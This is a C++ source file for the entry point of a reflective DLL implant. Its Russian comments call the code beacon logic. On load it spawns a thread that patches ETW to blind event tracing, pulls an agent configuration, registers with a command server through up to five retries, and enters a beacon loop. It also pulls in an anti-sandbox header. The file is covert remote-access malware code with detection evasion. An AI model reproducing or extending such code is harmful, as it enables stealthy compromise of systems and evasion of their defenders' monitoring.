#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <windows.h>
#include "ReflectiveLoader.h"
#include "core/agent.h"
#include "core/AgentConfig.h"
#include "core/GetTargetInfo.h"
#include "Utils/etw_patching.h"
#include "anti-sandbox/antisandbox.h"

extern "C" HINSTANCE hAppInstance;

// ---------------------------------------------------------------------------
// BeaconThread — логика бикона в отдельном потоке (без main()).
// ---------------------------------------------------------------------------
static DWORD WINAPI BeaconThread(LPVOID lpParameter) {
    (void)lpParameter;

    etwpatching();

    AgentConfig cfg = GetAgentConfig();
    TargetInfo  info = {};

    // Регистрируемся: выходим на ПЕРВОМ успехе, не копим провалы.
    bool registered = false;
    for (int i = 0; i < 5; i++) {
        MyString id = RegisterAgent(info, cfg);
        if (!id.empty()) {
            registered = true;
            break;
        }
        Sleep(2000);
    }

    if (!registered) return 1;

    BeaconLoop(cfg);
    return 0;
}

// ---------------------------------------------------------------------------
// DllMain — точка входа reflective DLL.
// ---------------------------------------------------------------------------
BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD dwReason, LPVOID lpReserved) {
    BOOL bReturnValue = TRUE;
    switch (dwReason) {
        case DLL_QUERY_HMODULE:
            if (lpReserved != NULL)
                *(HMODULE *)lpReserved = hAppInstance;
            break;

        case DLL_PROCESS_ATTACH: {
            hAppInstance = hinstDLL;
            HANDLE hThread = CreateThread(NULL, 0, BeaconThread, NULL, 0, NULL);
            if (hThread)
                CloseHandle(hThread);
            break;
        }

        case DLL_PROCESS_DETACH:
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
            break;
    }
    return bReturnValue;
}
